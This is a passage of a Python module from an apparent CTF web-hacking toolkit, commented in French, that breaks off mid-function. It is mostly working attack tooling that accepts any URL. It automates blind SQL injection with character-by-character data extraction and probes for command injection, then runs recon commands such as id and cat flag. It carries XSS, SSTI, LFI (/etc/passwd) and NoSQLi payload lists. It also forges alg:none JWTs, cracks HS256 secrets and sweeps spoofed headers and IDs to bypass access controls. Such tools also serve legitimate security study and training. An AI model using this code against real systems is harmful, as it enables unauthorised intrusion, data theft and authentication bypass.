"""Boîte à outils web plus poussée : injection SQL aveugle (boolean-based et
time-based) avec extraction automatique par recherche dichotomique, et
testeurs rapides XSS / SSTI / LFI / commande / NoSQLi / JWT.

Tout ceci cible le service **fourni par le challenge** (host/port/URL de
l'énoncé) — ce sont des outils pédagogiques de CTF, pas des scanners de
masse : il n'y a ni crawling automatique ni liste de cibles.
"""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import secrets
import string
import time
import urllib.parse
from dataclasses import dataclass, field
from typing import Literal

import httpx

PRINTABLE = string.printable[:95]  # espace -> ~ (codes 32..126)

# ── Gabarits SQL par moteur ──────────────────────────────────────────────
SQL_ENGINES = {
    "mysql": {
        "length": "LENGTH({q})",
        "char_at": "ASCII(SUBSTRING({q},{i},1))",
        "sleep_if": "IF({cond},SLEEP({delay}),0)",
    },
    "postgres": {
        "length": "LENGTH({q})",
        "char_at": "ASCII(SUBSTRING({q},{i},1))",
        "sleep_if": "(CASE WHEN {cond} THEN pg_sleep({delay}) ELSE pg_sleep(0) END)",
    },
    "mssql": {
        "length": "LEN({q})",
        "char_at": "ASCII(SUBSTRING({q},{i},1))",
        "sleep_if": "IF {cond} WAITFOR DELAY '0:0:{delay}'",  # usage particulier (statement, pas expression)
    },
    "sqlite": {
        "length": "LENGTH({q})",
        "char_at": "UNICODE(SUBSTR({q},{i},1))",
        "sleep_if": None,  # pas de sleep natif -> non supporté en time-based
    },
}

# Payload "wrapper" classiques pour sortir d'une chaîne/entier et injecter une
# condition booléenne — l'utilisateur choisit celui qui correspond au contexte
# (après test manuel ou via /sqli/calibrate).
#
# Piège vérifié en conditions réelles (dry-run sur un faux formulaire de
# login) : les wrappers "AND" supposent que la condition de base (ex:
# id=1, password='x') est déjà VRAIE sans l'injection -- vrai pour un
# id d'URL, FAUX pour un champ de login (password='x' est faux puisque ce
# n'est jamais le vrai mot de passe). Sur un login, `AND (cond)` reste
# bloqué à faux quelle que soit `cond` : il faut OR pour que `cond` seule
# décide, et c'est justement le cas le plus courant en CTF web.
BOOLEAN_WRAPPERS = {
    "int": "{base} AND ({cond})",
    "int_or": "{base} OR ({cond})",
    "string_single": "{base}' AND ({cond}) AND '1'='1",
    "string_double": '{base}" AND ({cond}) AND "1"="1',
    "string_single_comment": "{base}' AND ({cond})-- -",
    "string_double_comment": '{base}" AND ({cond})-- -',
    "string_single_or_comment": "{base}' OR ({cond})-- -",
    "string_double_or_comment": '{base}" OR ({cond})-- -',
}


@dataclass
class Oracle:
    mode: Literal["marker_present", "marker_absent", "length_diff", "status_diff", "time"]
    true_marker: str | None = None
    true_len: int | None = None
    false_len: int | None = None
    tolerance: int = 0
    true_status: int | None = None
    time_threshold: float = 3.0


def make_client(via_caido: bool = False, timeout: float = 15) -> httpx.AsyncClient:
    """Client httpx nu, ou routé à travers le proxy Caido si demandé (c'est
    ainsi que toute requête faite par le toolkit atterrit dans l'historique
    de Caido, exactement comme un navigateur configuré avec son proxy)."""
    if not via_caido:
        return httpx.AsyncClient(follow_redirects=True, timeout=timeout)
    from . import caido_integration
    proxy = caido_integration.get_caido_proxy_url()
    ca_cert = caido_integration.get_caido_ca_cert_path()
    return httpx.AsyncClient(follow_redirects=True, timeout=timeout, proxy=proxy,
                              verify=ca_cert or False)


async def send_request(client: httpx.AsyncClient, url: str, method: str = "GET",
                        data: str | None = None, headers: dict | None = None,
                        cookie: str | None = None, timeout: float = 15,
                        payload: str | None = None) -> tuple[httpx.Response | None, float, str | None]:
    hdrs = dict(headers or {})
    # Point d'injection libre : si l'appelant passe le payload utilisé pour
    # cette requête, on remplace {PAYLOAD} AUSSI dans le cookie et dans chaque
    # en-tête -- la cible du payload n'est plus limitée à l'URL/au corps POST
    # (ex: SQLi/commande/LFI dans un cookie ou un en-tête comme
    # X-Forwarded-For). url/data sont déjà substitués par l'appelant.
    if payload is not None:
        hdrs = {k: (v.replace("{PAYLOAD}", payload) if isinstance(v, str) else v) for k, v in hdrs.items()}
        if cookie:
            cookie = cookie.replace("{PAYLOAD}", payload)
    if cookie:
        hdrs["Cookie"] = cookie
    start = time.monotonic()
    try:
        if method.upper() == "POST":
            # sans Content-Type explicite, la plupart des backends (PHP en tête)
            # ne remplissent jamais $_POST et le corps est silencieusement
            # ignoré -- vérifié en pratique (root-me web-serveur/ch54 : la
            # même requête ne déclenche rien sans ce header, et fonctionne
            # avec). Ne pas écraser un Content-Type déjà fourni par l'appelant
            # (ex: JSON brut pour une API).
            if data is not None and not any(k.lower() == "content-type" for k in hdrs):
                hdrs["Content-Type"] = "application/x-www-form-urlencoded"
            resp = await client.post(url, content=data, headers=hdrs, timeout=timeout)
        else:
            resp = await client.get(url, headers=hdrs, timeout=timeout)
        elapsed = time.monotonic() - start
        return resp, elapsed, None
    except Exception as e:  # noqa: BLE001
        elapsed = time.monotonic() - start
        return None, elapsed, str(e)


def evaluate_oracle(resp: httpx.Response | None, elapsed: float, oracle: Oracle) -> bool:
    if oracle.mode == "time":
        return elapsed >= oracle.time_threshold
    if resp is None:
        return False
    if oracle.mode == "marker_present":
        return (oracle.true_marker or "") in resp.text
    if oracle.mode == "marker_absent":
        return (oracle.true_marker or "") not in resp.text
    if oracle.mode == "status_diff":
        return resp.status_code == (oracle.true_status or 200)
    if oracle.mode == "length_diff":
        n = len(resp.text)
        if oracle.true_len is None or oracle.false_len is None:
            return False
        return abs(n - oracle.true_len) <= abs(n - oracle.false_len)
    return False


def build_payload(wrapper: str, base: str, cond: str) -> str:
    tmpl = BOOLEAN_WRAPPERS.get(wrapper, BOOLEAN_WRAPPERS["int"])
    return tmpl.format(base=base, cond=cond)


SQL_ERROR_SIGNATURES = re.compile(
    r"SQL syntax.*MySQL|Warning.*\bmysqli?\b|valid MySQL result|MySqlException|"
    r"PostgreSQL.*ERROR|pg_query\(\)|supplied argument is not a valid PostgreSQL|"
    r"SQLite3?::|SQLSTATE\[|sqlite3\.OperationalError|unrecognized token|near \"|"
    r"Unclosed quotation mark|Microsoft OLE DB Provider for SQL Server|"
    r"ORA-[0-9]{5}|SQL command not properly ended|Syntax error.*query expression",
    re.I,
)


async def sqli_auto_detect(
    *, url_template: str, method: str, data_template: str | None,
    headers: dict | None, cookie: str | None, base_value: str = "1",
    via_caido: bool = False, request_timeout: float = 10.0,
) -> dict:
    """Essaie TOUT (signature d'erreur, puis chaque wrapper booléen connu)
    au lieu de demander à l'utilisateur de deviner/choisir le bon à la main
    avant même de pouvoir commencer -- c'était le principal reproche sur les
    "options avancées" du module SQLi."""
    async with make_client(via_caido, timeout=request_timeout) as client:
        probe_payload = base_value + "'"
        url = url_template.replace("{PAYLOAD}", probe_payload)
        data = data_template.replace("{PAYLOAD}", probe_payload) if data_template else None
        resp, _, _ = await send_request(client, url, method, data, headers, cookie, request_timeout, payload=probe_payload)
        if resp is not None:
            m = SQL_ERROR_SIGNATURES.search(resp.text)
            if m:
                return {
                    "mode": "error_based",
                    "verdict": f'Erreur SQL déclenchée avec un simple quote -- signature : "{m.group(0)}". '
                               "Injectable en error-based (pas besoin de wrapper booléen ici).",
                    "evidence": resp.text[max(0, m.start() - 80):m.end() + 80],
                    "wrapper": None, "oracle_mode": None,
                }

        attempts = []
        for name in BOOLEAN_WRAPPERS:
            true_payload = build_payload(name, base_value, "1=1")
            false_payload = build_payload(name, base_value, "1=2")
            url_t = url_template.replace("{PAYLOAD}", true_payload)
            url_f = url_template.replace("{PAYLOAD}", false_payload)
            data_t = data_template.replace("{PAYLOAD}", true_payload) if data_template else None
            data_f = data_template.replace("{PAYLOAD}", false_payload) if data_template else None
            resp_t, _, err_t = await send_request(client, url_t, method, data_t, headers, cookie, request_timeout, payload=true_payload)
            resp_f, _, err_f = await send_request(client, url_f, method, data_f, headers, cookie, request_timeout, payload=false_payload)
            if resp_t is None or resp_f is None:
                attempts.append({"wrapper": name, "note": f"erreur réseau: {err_t or err_f}"})
                continue
            len_t, len_f = len(resp_t.text), len(resp_f.text)
            status_t, status_f = resp_t.status_code, resp_f.status_code
            words_t, words_f = set(resp_t.text.split()), set(resp_f.text.split())
            only_true = [w for w in (words_t - words_f) if 3 <= len(w) <= 40]
            diff_len = abs(len_t - len_f)
            attempts.append({
                "wrapper": name, "len_true": len_t, "len_false": len_f,
                "status_true": status_t, "status_false": status_f, "diff_len": diff_len,
                "marker_candidate": only_true[0] if only_true else None,
            })
            if status_t != status_f or diff_len > 0:
                oracle_mode = "status_diff" if status_t != status_f else ("marker_present" if only_true else "length_diff")
                return {
                    "mode": "boolean_based",
                    "verdict": f"Wrapper trouvé automatiquement : {name} (oracle : {oracle_mode}) -- "
                               "différence nette entre 1=1 et 1=2.",
                    "wrapper": name, "oracle_mode": oracle_mode,
                    "true_status": status_t, "true_len": len_t, "false_len": len_f,
                    "true_marker": only_true[0] if only_true else None,
                    "attempts": attempts,
                }

    return {
        "mode": None,
        "verdict": "Aucun wrapper ni signature d'erreur ne distingue 1=1 de 1=2 -- ce champ ne semble "
                   "pas injectable (ou une protection filtre les caractères), ou la page change à "
                   "chaque chargement (horodatage, jeton...) et brouille la comparaison.",
        "wrapper": None, "oracle_mode": None, "attempts": attempts,
    }


@dataclass
class ExtractProgress:
    extracted: str = ""
    length: int | None = None
    requests_sent: int = 0
    done: bool = False
    truncated_by_budget: bool = False
    error: str | None = None


async def blind_extract(
    *, url_template: str, method: str, data_template: str | None,
    headers: dict | None, cookie: str,
    oracle: Oracle, engine: str, wrapper: str, base_value: str,
    query: str, max_length: int, time_based_delay: float, time_based: bool,
    request_timeout: float, time_budget_seconds: float, via_caido: bool = False,
) -> ExtractProgress:
    """Extraction par dichotomie : d'abord la longueur de `query`, puis
    chaque caractère par recherche binaire sur le code ASCII (log2(95) ~ 7
    requêtes par caractère -- bien plus rapide qu'un parcours linéaire)."""
    eng = SQL_ENGINES.get(engine)
    if eng is None:
        return ExtractProgress(error=f"moteur inconnu: {engine}")
    if time_based and eng["sleep_if"] is None:
        return ExtractProgress(error=f"{engine} ne supporte pas l'extraction par délai ici")

    progress = ExtractProgress()
    deadline = time.monotonic() + time_budget_seconds

    async def ask(cond: str) -> bool:
        if time.monotonic() > deadline:
            raise TimeoutError("budget de temps dépassé")
        if time_based:
            # IF/CASE renvoie 0 dans tous les cas (après avoir dormi si la
            # condition est vraie) -> on compare juste à 0 pour rester une
            # expression booléenne valide dans le wrapper (seul le délai
            # mesuré compte, pas le résultat de la page).
            sleep_expr = eng["sleep_if"].format(cond=cond, delay=time_based_delay)
            payload = build_payload(wrapper, base_value, f"0=({sleep_expr})" if engine != "mssql" else sleep_expr)
        else:
            payload = build_payload(wrapper, base_value, cond)
        url = url_template.replace("{PAYLOAD}", payload)
        data = data_template.replace("{PAYLOAD}", payload) if data_template else None
        async with make_client(via_caido, timeout=request_timeout) as client:
            resp, elapsed, err = await send_request(client, url, method, data, headers, cookie, request_timeout, payload=payload)
        progress.requests_sent += 1
        if err and oracle.mode != "time":
            return False
        return evaluate_oracle(resp, elapsed, oracle)

    try:
        # 0. auto-test : une condition toujours vraie doit remonter vraie et
        # une toujours fausse doit remonter fausse avec CE wrapper précis,
        # sinon toute la dichotomie qui suit renvoie silencieusement 0/vide
        # sans jamais le dire (bug vérifié en conditions réelles : wrapper
        # "AND" utilisé sur un champ dont la valeur de base n'est jamais
        # vraie, ex: password='x' sur un login -- la condition injectée
        # n'a alors plus aucune influence sur le résultat).
        sanity_true = await ask("1=1")
        sanity_false = await ask("1=2")
        if not sanity_true or sanity_false:
            return ExtractProgress(
                requests_sent=progress.requests_sent,
                error=("Le wrapper ne semble pas fonctionner sur ce point d'injection : "
                       "une condition toujours vraie (1=1) ne remonte pas vraie, ou une "
                       "toujours fausse (1=2) ne remonte pas fausse. Vérifie le calibrage, "
                       "ou essaie un wrapper OR (string_single_or_comment) si la valeur de "
                       "base de ce champ n'est jamais vraie par elle-même (ex: un champ de "
                       "mot de passe)."),
            )

        # 1. longueur par dichotomie (bornes 0..max_length)
        lo, hi = 0, max_length
        length_cond_fn = lambda n: f"{eng['length'].format(q=query)}>{n}"  # noqa: E731
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if await ask(length_cond_fn(mid - 1)):
                lo = mid
            else:
                hi = mid - 1
        progress.length = lo

        # 2. chaque caractère par dichotomie sur le code ASCII [32,126]
        out = []
        for i in range(1, lo + 1):
            clo, chi = 32, 126
            while clo < chi:
                cmid = (clo + chi + 1) // 2
                cond = f"{eng['char_at'].format(q=query, i=i)}>={cmid}"
                if await ask(cond):
                    clo = cmid
                else:
                    chi = cmid - 1
            out.append(chr(clo))
            progress.extracted = "".join(out)
        progress.done = True
    except TimeoutError:
        progress.truncated_by_budget = True
    except Exception as e:  # noqa: BLE001
        progress.error = str(e)
    return progress


# ── Payloads XSS / SSTI / LFI / commande / NoSQLi (listes classiques) ──
XSS_PAYLOADS = [
    "<script>alert(1)</script>",
    "\"><script>alert(1)</script>",
    "'><script>alert(1)</script>",
    "<img src=x onerror=alert(1)>",
    "<svg onload=alert(1)>",
    "javascript:alert(1)",
    "<body onload=alert(1)>",
    "\"autofocus onfocus=alert(1) x=\"",
]

SSTI_POLYGLOTS = {
    "jinja2/twig": "{{7*7}}",
    "freemarker": "${7*7}",
    "velocity": "#set($x=7*7)$x",
    "erb_ruby": "<%= 7*7 %>",
    "smarty": "{7*7}",
    "pug": "#{7*7}",
}
SSTI_EXPECTED = "49"

LFI_PAYLOADS = [
    "../../../../../../etc/passwd",
    "....//....//....//....//etc/passwd",
    "/etc/passwd",
    "php://filter/convert.base64-encode/resource=index.php",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..\\..\\..\\..\\windows\\win.ini",
]
LFI_MARKERS = ["root:x:0:0", "[extensions]", "<?php"]

CMDI_PAYLOADS_TIME = [
    "; sleep {d}",
    "| sleep {d}",
    "`sleep {d}`",
    "$(sleep {d})",
    "; ping -c {d} 127.0.0.1",
]

NOSQLI_PAYLOADS = [
    {"$ne": None},
    {"$ne": ""},
    {"$gt": ""},
    {"$regex": "^a"},
    "' || '1'=='1",
    "admin' || '1'=='1",
]


def is_xss_hit(payload: str, text: str) -> bool:
    """Un payload HTML (<script>, onerror=...) qui réapparaît tel quel dans la
    réponse EST une preuve d'échappement manquant -- l'échappement l'aurait
    changé. Mais "javascript:alert(1)" n'a aucun caractère spécial HTML :
    html.escape() ne le modifie pas, donc il "réapparaît tel quel" même
    PARFAITEMENT échappé, sur n'importe quelle page qui réaffiche le
    paramètre en texte simple -- faux positif vérifié en pratique sur un
    serveur de test qui échappait correctement. Ce payload n'est dangereux
    que dans un contexte href/src ; on ne le compte que là."""
    idx = text.find(payload)
    if idx == -1:
        return False
    if payload != "javascript:alert(1)":
        return True
    before = text[max(0, idx - 20):idx].lower()
    return before.endswith(("href=\"", "href='", "src=\"", "src='"))


FLAG_RE = re.compile(r"[A-Za-z0-9_]{2,15}\{[^{}\r\n]{2,160}\}")


def _looks_like_flag(m: str) -> bool:
    """FLAG_RE est délibérément permissif (préfixes de flag très variables
    selon la plateforme : FLAG{}, rootme{}, FMCTF{}...), mais sur une VRAIE
    page web ça matche aussi n'importe quelle règle CSS inline -- vérifié en
    pratique : html{color-scheme:light dark;background:...} ressort comme
    "flag trouvé" sur une page qui n'a jamais eu de CTF. Un point-virgule
    (séparateur d'instructions CSS/JS) n'apparaît essentiellement jamais
    dans un vrai flag -- filtre simple qui élimine ce faux positif sans
    restreindre les préfixes de flag légitimes."""
    return ";" not in m
# Beaucoup de challenges root-me "web-serveur" ne donnent pas un flag au
# format classique category{...} mais une phrase en clair ("the validation
# password is: X", "le mot de passe est X") à recopier sur le site -- un
# testeur qui ne cherche QUE le format category{...} dit "pas de flag" à tort
# alors que la réponse est juste là dans la page (vérifié en pratique :
# root-me web-serveur ch68 répondait "pas de flag" malgré "the validation
# password is: Ip_$po0Fing" visible dans body_preview).
_HINT_RE = re.compile(
    r"(mot de passe|password|r[ée]ponse|answer|secret|flag|code de validation)"
    r"\s*(?:de validation)?\s*(?:is|:|est)?\s*[:\-]?\s*([^\s][^\n]{2,80})",
    re.I,
)
_HINT_SENTENCE_RE = re.compile(r"\b(you|because|should|this|please|your|that|have|are|with)\b", re.I)


_BYPASS_HEADER_SETS: list[dict[str, str]] = [
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Forwarded-For": "192.168.1.1"},
    {"X-Forwarded-For": "10.0.0.1"},
    {"X-Forwarded-For": "localhost"},
    {"X-Real-IP": "127.0.0.1"},
    {"X-Originating-IP": "127.0.0.1"},
    {"X-Client-IP": "127.0.0.1"},
    {"X-Forwarded-Host": "localhost"},
    {"User-Agent": "admin"},
    {"User-Agent": "Googlebot/2.1 (+http://www.google.com/bot.html)"},
    {"User-Agent": "curl/7.68.0"},
]


async def bypass_sweep(url: str, cookie: str | None = None, via_caido: bool = False) -> dict:
    """Essaie d'un coup les en-têtes de contournement les plus courants en
    CTF (IP interne via X-Forwarded-For/X-Real-IP/X-Client-IP, User-Agent
    admin/bot/curl) au lieu de les cocher un par un à la main -- compare
    chaque réponse à une requête de référence sans en-tête spécial."""
    async with make_client(via_caido) as client:
        base_resp, _, _ = await send_request(client, url, "GET", None, None, cookie)
        base_status = base_resp.status_code if base_resp else None
        base_len = len(base_resp.text) if base_resp else None

        results = []
        for hdrs in _BYPASS_HEADER_SETS:
            resp, _, err = await send_request(client, url, "GET", None, hdrs, cookie)
            if resp is None:
                results.append({"headers": hdrs, "error": err})
                continue
            found = find_flag_hints(resp.text)
            differs = resp.status_code != base_status or len(resp.text) != base_len
            results.append({
                "headers": hdrs, "status": resp.status_code, "length": len(resp.text),
                "differs_from_baseline": differs, "flags": found["flags"], "hints": found["hints"],
            })

    # un hint peut apparaître dans TOUTES les réponses (texte générique de la
    # page) -- seul un hint qui diffère aussi de la baseline est un vrai
    # signal, sinon le premier essai "qui diffère" prenait le pas sur celui
    # qui contient en fait la vraie réponse (bug vérifié en pratique : sur
    # ch68, X-Forwarded-For 127.0.0.1 diffère sans contenir le mot de passe,
    # alors que 192.168.1.1 le contient -- le second doit gagner).
    promising = [r for r in results if r.get("differs_from_baseline") and (r.get("flags") or r.get("hints") or True)]
    flag_hit = next((r for r in promising if r.get("flags")), None)
    hint_hit = next((r for r in promising if r.get("hints")), None)
    if flag_hit:
        verdict = f"Flag trouvé avec {flag_hit['headers']} : {flag_hit['flags'][0]}"
    elif hint_hit:
        verdict = f"Indice trouvé avec {hint_hit['headers']} : {' / '.join(hint_hit['hints'])}"
    elif promising:
        best = promising[0]
        verdict = (f"Différence trouvée avec {best['headers']} -- statut {base_status}->{best['status']}, "
                   f"longueur {base_len}->{best['length']}. Regarde ses hints/flags.")
    else:
        verdict = ("Aucun des en-têtes courants testés ne change la réponse -- essaie une valeur précise "
                   "à la main (ci-dessus), ou ce n'est pas la bonne piste pour ce point.")
    return {"verdict": verdict, "baseline": {"status": base_status, "length": base_len},
            "promising": promising, "results": results}


def find_flag_hints(text: str) -> dict:
    """Flags au format classique + phrases "le mot de passe est X" etc,
    tags HTML neutralisés avant la recherche de ces dernières pour ne pas
    rater une valeur coupée par un <strong> ou un retour à la ligne."""
    flags = [m for m in FLAG_RE.findall(text) if _looks_like_flag(m)]
    # les marqueurs de commentaire (<!-- -->) sont retirés À PART, en gardant
    # le contenu : un commentaire n'a souvent aucun ">" dedans, donc le
    # strip-tags générique juste après avalerait tout le commentaire (et le
    # mot de passe avec) comme si c'était une seule balise géante -- bug
    # vérifié en pratique (root-me web-serveur ch1 : mot de passe perdu).
    clean = re.sub(r"<!--|-->", " ", text)
    clean = re.sub(r"<[^>]+>", " ", clean)
    clean = re.sub(r"[ \t]+", " ", clean)
    hints = []
    for m in _HINT_RE.finditer(clean):
        value = m.group(2).strip()
        # un mot de passe/flag divulgué est un token court et dense -- un
        # match qui dérive sur une phrase normale (ex: le label HTML
        # générique "Password:" suivi d'une phrase d'aide sans rapport,
        # présente même SANS la faille) n'est pas un indice utile et noie
        # les vrais (vérifié en pratique : le sweep de contournement d'en-tête
        # sur ch68 classait ce faux indice avant le vrai mot de passe).
        if len(value.split()) > 4 or _HINT_SENTENCE_RE.search(value):
            continue
        hints.append(m.group(0).strip())
    return {"flags": flags, "hints": hints[:5]}


def jwt_decode(token: str) -> dict:
    parts = token.split(".")
    if len(parts) < 2:
        raise ValueError("JWT invalide (attendu header.payload.signature)")

    def b64(s: str) -> bytes:
        pad = "=" * (-len(s) % 4)
        return base64.urlsafe_b64decode(s + pad)

    header = json.loads(b64(parts[0]))
    payload = json.loads(b64(parts[1]))
    signature = parts[2] if len(parts) > 2 else ""
    return {"header": header, "payload": payload, "signature": signature}


def jwt_forge_alg_none(payload: dict) -> str:
    def b64(obj: dict) -> str:
        raw = json.dumps(obj, separators=(",", ":")).encode()
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()
    header = {"alg": "none", "typ": "JWT"}
    return f"{b64(header)}.{b64(payload)}."


def jwt_crack_hs256(token: str, wordlist_path: str, max_candidates: int = 200_000) -> dict:
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError("JWT invalide")
    signing_input = f"{parts[0]}.{parts[1]}".encode()
    target_sig = parts[2]

    def b64url(raw: bytes) -> str:
        return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

    tried = 0
    with open(wordlist_path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            secret = line.rstrip("\n")
            if not secret:
                continue
            tried += 1
            if tried > max_candidates:
                return {"found": False, "tried": tried}
            sig = hmac.new(secret.encode(), signing_input, hashlib.sha256).digest()
            if b64url(sig) == target_sig:
                return {"found": True, "secret": secret, "tried": tried}
    return {"found": False, "tried": tried}


_CMDI_SEPARATORS = ["; {cmd}", "| {cmd}", "|| {cmd}", "&& {cmd}", "`{cmd}`", "$({cmd})", "\n{cmd}"]
_CMDI_RECON_CMDS = ["id", "whoami", "pwd", "cat flag.txt", "cat flag", "cat /flag.txt", "ls -la"]


async def cmdi_auto_detect(
    *, url_template: str, method: str, data_template: str | None,
    headers: dict | None, cookie: str | None, base_value: str = "",
    via_caido: bool = False, request_timeout: float = 10.0,
) -> dict:
    """Injection de commande à sortie reflétée (pas que time-based aveugle) :
    place un marqueur unique derrière chaque séparateur courant (; | || &&
    backticks $()), et si la sortie d'un echo apparaît dans la réponse,
    enchaîne direct quelques commandes de reconnaissance utiles (id, whoami,
    cat flag...) -- sans que l'utilisateur ait à deviner le séparateur ni à
    relancer une requête par commande à la main."""
    marker = "ctftk" + secrets.token_hex(4)
    attempts = []
    async with make_client(via_caido, timeout=request_timeout) as client:
        for sep in _CMDI_SEPARATORS:
            payload = base_value + sep.format(cmd=f"echo {marker}")
            url = url_template.replace("{PAYLOAD}", payload)
            data = data_template.replace("{PAYLOAD}", payload) if data_template else None
            resp, _, err = await send_request(client, url, method, data, headers, cookie, request_timeout, payload=payload)
            found = marker in resp.text if resp is not None else False
            attempts.append({"separator": sep, "marker_found": found,
                              "status": resp.status_code if resp else None, "error": err})
            if found:
                recon = []
                for cmd in _CMDI_RECON_CMDS:
                    p = base_value + sep.format(cmd=cmd)
                    u = url_template.replace("{PAYLOAD}", p)
                    d = data_template.replace("{PAYLOAD}", p) if data_template else None
                    r, _, _ = await send_request(client, u, method, d, headers, cookie, request_timeout, payload=p)
                    if r is not None:
                        found_hints = find_flag_hints(r.text)
                        recon.append({"cmd": cmd, "status": r.status_code, "output_excerpt": r.text[:500],
                                      "flags": found_hints["flags"], "hints": found_hints["hints"]})
                return {
                    "verdict": f"Injection confirmée avec le séparateur {sep!r} (marqueur retrouvé dans la réponse).",
                    "separator": sep, "marker": marker, "attempts": attempts, "recon": recon,
                }
    return {
        "verdict": "Aucun séparateur courant ne fait ressortir le marqueur dans la réponse -- la sortie de "
                   "commande n'est peut-être pas reflétée directement : essaie le test time-based (aveugle) "
                   "dans la carte \"Autres injections\" à la place.",
        "separator": None, "marker": marker, "attempts": attempts, "recon": [],
    }


async def idor_sweep(
    url_template: str, ids: list[str], cookie: str | None = None, via_caido: bool = False,
) -> dict:
    """Essaie chaque ID d'une liste à la place de {ID} dans l'URL (accès à
    la ressource d'un autre utilisateur sans y être autorisé) -- compare
    chaque réponse à celle du premier ID pour repérer celles qui diffèrent
    vraiment (contenu propre à cet ID) plutôt que de juste lister des 200
    partout, ce qui n'indique rien par soi-même."""
    async with make_client(via_caido) as client:
        results = []
        ref_len = None
        for i in ids:
            url = url_template.replace("{ID}", str(i))
            resp, _, err = await send_request(client, url, "GET", None, None, cookie)
            if resp is None:
                results.append({"id": i, "error": err})
                continue
            found = find_flag_hints(resp.text)
            length = len(resp.text)
            if ref_len is None:
                ref_len = length
            results.append({
                "id": i, "status": resp.status_code, "length": length,
                "differs_from_first": length != ref_len,
                "flags": found["flags"], "hints": found["hints"],
            })

    hits = [r for r in results if r.get("flags") or r.get("hints")]
    if hits:
        verdict = f"{len(hits)} ID avec un indice/flag trouvé -- regarde `hits`."
    elif any(r.get("differs_from_first") for r in results):
        verdict = "Certains ID donnent une réponse de longueur différente -- probable accès à des données distinctes, regarde `results`."
    else:
        verdict = "Tous les ID testés renvoient une réponse de même longueur -- soit aucun n'est accessible, soit la page ne change pas assez pour qu'on le voie à l'oeil (vérifie à la main)."
    return {"verdict": verdict, "hits": hits, "results": results}


# ── Proxy local de navigation : sert la cible depuis NOTRE origine pour
# pouvoir cliquer DANS la page affichée (impossible sur un iframe d'une autre
# origine, restriction du navigateur -- même Burp a besoin d'un proxy local
# pour ça). Réécrit href/src/action/srcset et les url() CSS vers le proxy,
# et injecte un petit script qui signale au parent l'élément cliqué (mode
# "sélection" activé depuis l'UI) plutôt que de naviguer -- l'UI reconstruit
# alors le même type de "candidat" que le scan de page fournit déjà.
PROXY_SKIP_RESPONSE_HEADERS = {
    "content-length", "content-encoding", "transfer-encoding", "connection",
    "x-frame-options", "content-security-policy", "content-security-policy-report-only",
    "strict-transport-security", "set-cookie",
}
PROXY_SKIP_REQUEST_HEADERS = {"host", "content-length", "connection", "accept-encoding", "origin", "cookie"}

_PROXY_CLICK_SCRIPT = """
<script>(function(){
  var pickMode = false;
  window.addEventListener('message', function(e){
    if (e.data && e.data.type === 'ctftk-set-pick-mode') pickMode = !!e.data.on;
  });
  function fieldsOf(form){
    return [].slice.call(form.elements).filter(function(x){return x.name;}).map(function(x){
      return {name: x.name, type: x.type || 'text', value: x.value || ''};
    });
  }
  function describe(el){
    var form = (el.closest && el.closest('form')) || null;
    var isField = ['input', 'textarea', 'select'].indexOf(el.tagName.toLowerCase()) !== -1;
    window.parent.postMessage({
      type: 'ctftk-picked',
      kind: isField ? 'form-field' : (el.tagName === 'A' ? 'link' : 'element'),
      fieldName: isField ? el.getAttribute('name') : null,
      text: (el.textContent || el.value || '').trim().slice(0, 80),
      rawHref: el.tagName === 'A' ? el.getAttribute('href') : null,
      formAction: form ? form.getAttribute('action') : null,
      formMethod: form ? (form.getAttribute('method') || 'GET').toUpperCase() : null,
      formFields: form ? fieldsOf(form) : null,
    }, '*');
  }
  document.addEventListener('mouseover', function(e){
    if (!pickMode) return;
    try { e.target.style.outline = '2px solid #ff2f6e'; } catch (err) {}
  }, true);
  document.addEventListener('mouseout', function(e){
    if (!pickMode) return;
    try { e.target.style.outline = ''; } catch (err) {}
  }, true);
  document.addEventListener('click', function(e){
    if (!pickMode) return;
    e.preventDefault();
    e.stopPropagation();
    describe(e.target);
  }, true);
})();</script>
"""

_PROXY_ATTR_RE = re.compile(r'(\s(?:href|src|action|formaction)\s*=\s*)(["\'])([^"\']*)\2', re.I)
_PROXY_SRCSET_RE = re.compile(r'(\ssrcset\s*=\s*)(["\'])([^"\']*)\2', re.I)
_PROXY_CSSURL_RE = re.compile(r'url\(\s*(["\']?)([^)\'"]+)\1\s*\)', re.I)
_PROXY_FORM_TAG_RE = re.compile(r"<form\b[^>]*>", re.I)


def proxy_cookie_namespace(origin: str) -> str:
    """Préfixe de cookie propre à une cible (évite que deux cibles proxyées
    dans le même navigateur se marchent dessus sur le même nom de cookie)."""
    return "ctftkpx_" + hashlib.md5(origin.encode()).hexdigest()[:10] + "__"


def _proxy_wrap(abs_url: str, proxy_base: str) -> str:
    return f"{proxy_base}?url={urllib.parse.quote(abs_url, safe='')}"


def rewrite_html_for_proxy(html_text: str, base_url: str, proxy_base: str = "/api/web/proxy") -> str:
    def _fix_form_tag(m: re.Match) -> str:
        tag = m.group(0)
        action_match = re.search(r'\baction\s*=\s*(["\'])(.*?)\1', tag, re.I)
        if action_match and action_match.group(2).strip():
            return tag  # action non vide -- réécrite par le passage générique plus bas
        wrapped = _proxy_wrap(base_url, proxy_base)
        if action_match:
            start, end = action_match.span()
            return tag[:start] + f'action="{wrapped}"' + tag[end:]
        return tag[:5] + f' action="{wrapped}"' + tag[5:]

    def _rewrite_attr(m: re.Match) -> str:
        prefix, quote, value = m.group(1), m.group(2), m.group(3)
        v = value.strip()
        if not v or v.startswith(("#", "javascript:", "mailto:", "data:", "tel:")):
            return m.group(0)
        abs_url = urllib.parse.urljoin(base_url, v)
        return f"{prefix}{quote}{_proxy_wrap(abs_url, proxy_base)}{quote}"

    def _rewrite_srcset(m: re.Match) -> str:
        prefix, quote, value = m.group(1), m.group(2), m.group(3)
        parts = []
        for cand in value.split(","):
            cand = cand.strip()
            if not cand:
                continue
            bits = cand.split()
            abs_url = urllib.parse.urljoin(base_url, bits[0])
            rest = (" " + " ".join(bits[1:])) if len(bits) > 1 else ""
            parts.append(_proxy_wrap(abs_url, proxy_base) + rest)
        return f"{prefix}{quote}" + ", ".join(parts) + quote

    def _rewrite_cssurl(m: re.Match) -> str:
        quote, value = m.group(1), m.group(2)
        v = value.strip()
        if not v or v.startswith("data:"):
            return m.group(0)
